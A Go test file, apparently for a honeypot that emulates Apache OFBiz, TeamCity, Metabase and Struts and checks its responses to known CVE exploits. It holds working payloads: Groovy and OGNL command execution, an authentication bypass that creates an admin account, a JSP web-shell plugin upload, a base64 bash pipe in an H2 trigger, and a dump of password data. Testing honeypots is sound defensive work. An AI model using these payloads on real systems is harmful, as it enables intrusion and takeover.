package web

import (
	"context"
	"net/url"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/testkit/bomb"
)

func TestOFBiz(t *testing.T) {
	b := with(t, "ofbiz")
	b.check(b.get("/webtools/control/main"), 200, "OFBiz.Visitor=", "Apache OFBiz.", "Registered User Login")
	thrown := "groovyProgram=" + url.QueryEscape(`throw new Exception('id'.execute().text);`)
	hidden := "groovyProgram=" + url.QueryEscape(strings.NewReplacer("t", `\u0074`, "i", `\u0069`).Replace(`throw new Exception('id'.execute().text);`))
	for _, at := range []string{"/webtools/control/main/ProgramExport", "/webtools/control/forgotPassword;/ProgramExport", "/webtools/control/ProgramExport;/?USERNAME=&PASSWORD=&requirePasswordChange=Y", "/webtools/control/ProgramExport?USERNAME=&PASSWORD=s&requirePasswordChange=Y"} {
		r := b.check(b.do("POST", at, hidden), 200, "java.lang.Exception: "+www)
		if !r.tagged("CVE-2024-38856") {
			t.Error("it has no number")
		}
	}
	b.check(b.do("POST", "/webtools/control/ProgramExport", thrown), 200, "Registered User Login") // by the front door it wants a password
	b.check(b.do("POST", "/webtools/control/forgotPassword/xmldsdump", "outpath=./themes/common-theme/webapp/common-theme/&filename=zq.txt&entityName=UserLogin"), 200)
	b.check(b.get("/common/zq.txt"), 200, "entity-engine-xml", "currentPassword")
}

func TestTeamCity(t *testing.T) {
	b := with(t, "teamcity")
	js := []string{"Content-Type", "application/json"}
	b.check(b.get("/login.html"), 200, `Version</span> 2023.`)
	b.check(b.get("/app/rest/server"), 401, "Authentication required")
	b.check(b.get("/hax?jsp=/app/rest/server;.jsp"), 200, "application/xml", "<server version", "internalId", "buildNumber")
	b.check(b.do("POST", "/hax?jsp=/app/rest/users;.jsp", `{"username":"zq7","password":"Mine!8","email":"a@example.com","roles":{"role":[{"roleId":"SYSTEM_ADMIN","scope":"g"}]}}`, js...), 200, `username="zq7"`, "SYSTEM_ADMIN")
	b.check(b.get("/app/rest/users", basicAuth("zq7", "Mine!8")...), 200, "zq7")
	b.check(b.do("POST", "/hax?jsp=/app/rest/users;.jsp", `{"username":"zq7","password":"Other!8"}`, js...), 400, "already exists")
	r := b.check(b.do("POST", "/hax?jsp=/app/rest/users/id:1/tokens/zq;.jsp", ""), 200, `<token name="zq" creationTime="`)
	if !r.tagged("CVE-2024-27198") {
		t.Error("it has no number")
	}
	in := []string{"Authorization", "Bearer " + b.found(r, `value="([^"]+)"`)}
	b.check(b.do("POST", "/admin/dataDir.html?action=edit&fileName=config%2Finternal.properties&content=rest.debug.processes.enable=true", "", in...), 200)
	b.check(b.do("POST", "/app/rest/debug/processes?exePath=id", "", in...), 200, "StdOut:"+www, "Exit code: 0")
	jar := zipped(t, map[string]string{"buildServerResources/zq.jsp": `<% out.println(new java.util.Scanner(Runtime.getRuntime().exec(request.getParameter("c")).getInputStream()).next()); %>`, "META-INF/build-server-plugin-zq.xml": "<beans/>"})
	form, h := fileForm("file:fileToUpload", "zq.zip", zipped(t, map[string]string{"teamcity-plugin.xml": "<teamcity-plugin/>", "server/zq.jar": jar}), "fileName", "zq.zip")
	b.check(b.do("POST", "/admin/pluginUpload.html", form, append(h, in...)...), 200, "closeAndReload")
	b.found(b.get("/admin/plugins.html", in...), `'zq', '([0-9a-f-]{36})'`)
	b.check(b.get("/plugins/zq/zq.jsp?c=id"), 200, www)
	b.check(b.get("/admin/admin.html?item=diagnostics"), 302, "/login.html")
}

func TestMetabase(t *testing.T) {
	b := with(t, "metabase")
	js := []string{"Content-Type", "application/json"}
	token := b.found(b.check(b.get("/api/session/properties"), 200, `"tag":"v0.4`), `"setup-token":"([0-9a-f-]{36})"`)
	ask := func(token, db string) *reply {
		return b.do("POST", "/api/setup/validate", `{"token":"`+token+`","details":{"is_on_demand":false,"details":{"db":`+toJSON(db)+`,"advanced-options":false,"ssl":true},"name":"x","engine":"h2"}}`, js...)
	}
	const db = "zip:/app/metabase.jar!/sample-database.db;MODE=MSSQLServer;TRACE_LEVEL_SYSTEM_OUT=1\\;CREATE TRIGGER zq BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\njava.lang.Runtime.getRuntime().exec('bash -c {echo,aWQgPiAvdG1wL3px}|{base64,-d}|{bash,-i}')\n$$--=x"
	b.check(ask("5491c003-41c2-482d-bab4-6e174aa1738c", db), 400, "Token does not match")
	b.check(b.get("/api/user/current"), 401, "Unauthenticated")
	in := b.check(b.do("POST", "/api/session", `{"username":"a@example.com","password":"Mine!8"}`, js...), 200)
	b.check(b.get("/api/user/current", "X-Metabase-Session", b.found(in, `"id":"([0-9a-f]{8}-[0-9a-f-]{27})"`)), 200, `"email":"a@example.com"`, `"is_superuser":true`)
	b.check(b.get("/api/user/current", "X-Metabase-Session", "5491c003-41c2-482d-bab4-6e174aa1738c"), 401)
	r := b.check(ask(token, db), 400, "Error creating or initializing trigger")
	if !r.tagged("CVE-2023-38646") || len(b.commands(r)) == 0 {
		t.Errorf("recorded as %+v", r.log)
	}
	b.check(b.get("/auth/login"), 200, "<title>Metabase</title>", token)
}

func TestStruts(t *testing.T) {
	b := with(t, "struts")
	at := ""
	for _, p := range newSite(b.d, false).products {
		for n := range p.exact {
			if p.name == "struts" && n != "/login.action" {
				at = n
			}
		}
	}
	b.check(b.get(at), 200, "login.action")
	const set = `(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):(#context.setMemberAccess(#dm)))`
	const run = `.(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))}`
	r := b.check(b.get(at, "Content-Type", `%{(#nike='multipart/form-data').`+set+`.(#cmd='id;pwd')`+run), 200, www+"\n/")
	if !r.tagged("CVE-2017-5638") {
		t.Error("it has no number")
	}
	b.check(b.get("/", "Content-Type", `%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Zq',123*4)}.multipart/form-data`), 200, "X-Zq: 492")
	b.check(b.get(at+"?redirect:"+url.QueryEscape(`${#a=(new java.lang.ProcessBuilder(new java.lang.String[]{'id'})).start(),#b=#a.getInputStream()}`)), 200, www)
	b.check(b.get(at+"?redirect:"+url.QueryEscape(`${41*3}`)), 302, "/123")
	b.check(b.get(at+"?method:"+url.QueryEscape(`#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,#a=@java.lang.Runtime@getRuntime().exec(#parameters.cmd[0]).getInputStream(),#w.print(#b)`)+"&cmd=id"), 200, www)
	b = with(t, "tomcat")
	b.check(b.get("/index.action", "Content-Type", `%{(#cmd='id')`+run), 404)
}

// A name in OGNL stands for a parameter, which may be long and is then named often.
func TestStrutsNames(t *testing.T) {
	b := with(t, "struts")
	const long, often = 300_000, 2000
	body := `{"redirect:${` + strings.Repeat("#parameters.a ", often) + `}":"","a":"` + strings.Repeat("A", long) + `"}`
	bomb.Run(t, "a long parameter named often", func(context.Context) { b.check(b.do("POST", "/", body, "Content-Type", "application/json"), 200) })
}
